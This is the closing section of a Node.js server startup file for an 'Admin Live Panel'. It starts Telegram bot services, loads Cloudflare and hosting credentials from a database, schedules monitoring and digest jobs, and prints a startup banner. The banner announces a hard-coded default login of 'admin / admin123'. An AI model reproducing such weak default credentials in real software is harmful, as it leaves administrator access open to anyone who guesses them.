// --- Telegram Service Init ---
try {
  const telegramService = require('./services/telegram');
  telegramService.initialize();
} catch (err) {
  console.log('ℹ️ Telegram service not initialized (configure in Settings)');
}

// --- Per-Website Telegram Bot Manager Init ---
try {
  const tgBotManager = require('./services/tgBotManager');
  tgBotManager.initAll();
} catch (err) {
  console.log('ℹ️ TgBotManager not initialized:', err.message);
}

// --- Hydrate Cloudflare & Hosting env vars from DB before background jobs ---
async function hydrateHostingEnvFromDb() {
  try {
    const db = getAdapter();
    const rows = await db.all(
      `SELECT key, value FROM settings
        WHERE key IN (
          'cloudflare_token', 'cloudflare_email', 'cloudflare_account_id',
          'vps_host', 'panel_domain', 'panel_vps_host', 'panel_port'
        )`
    );
    const map = {};
    for (const r of rows) map[r.key] = String(r.value || '').trim();
    if (map.cloudflare_token)      process.env.CLOUDFLARE_API_TOKEN  = map.cloudflare_token;
    if (map.cloudflare_email)      process.env.CLOUDFLARE_API_EMAIL  = map.cloudflare_email;
    if (map.cloudflare_account_id) process.env.CLOUDFLARE_ACCOUNT_ID = map.cloudflare_account_id;
    if (map.vps_host)              process.env.VPS_HOST              = map.vps_host;
    if (map.panel_domain)          process.env.PANEL_DOMAIN          = map.panel_domain;
    if (map.panel_vps_host)        process.env.PANEL_VPS_HOST        = map.panel_vps_host;
    if (map.panel_port)            process.env.PANEL_PORT            = map.panel_port;
    if (map.cloudflare_token) {
      console.log('✅ Hydrated Cloudflare credentials from DB settings');
    }
  } catch (err) {
    console.warn('ℹ️ Could not hydrate hosting env from DB:', err.message);
  }
}

// --- Domain Monitor ---
hydrateHostingEnvFromDb().finally(() => {
  try {
    const domainMonitor = require('./jobs/domainMonitor');
    domainMonitor.start();
  } catch (err) {
    console.log('ℹ️ Domain monitor not started:', err.message);
  }
});

// --- Hourly notification digest (collapses low-severity events per owner) ---
try {
  const { runHourlyDigest } = require('./services/notification');
  const ONE_HOUR = 60 * 60 * 1000;
  // First run 15 min after boot so the panel isn't blank if a user just signed in
  setTimeout(() => { runHourlyDigest(io).catch(() => {}); }, 15 * 60 * 1000);
  setInterval(() => { runHourlyDigest(io).catch(() => {}); }, ONE_HOUR);
  console.log('✅ Notification digest job scheduled (hourly)');
} catch (err) {
  console.log('ℹ️ Notification digest not scheduled:', err.message);
}


// --- Start Server ---
server.listen(config.port, config.host, () => {
  console.log('');
  console.log('╔══════════════════════════════════════════════╗');
  console.log('║                                              ║');
  console.log('║     🚀 Admin Live Panel (ALP) v1.0.0        ║');
  console.log('║                                              ║');
  console.log(`║     Admin:  http://localhost:${config.port}/admin        ║`);
  console.log(`║     Demo:   http://localhost:${config.port}/demo         ║`);
  console.log(`║     API:    http://localhost:${config.port}/api          ║`);
  console.log('║                                              ║');
  console.log('║     Default login: admin / admin123          ║');
  console.log('║                                              ║');
  console.log('╚══════════════════════════════════════════════╝');
  console.log('');
});

module.exports = { app, server, io };

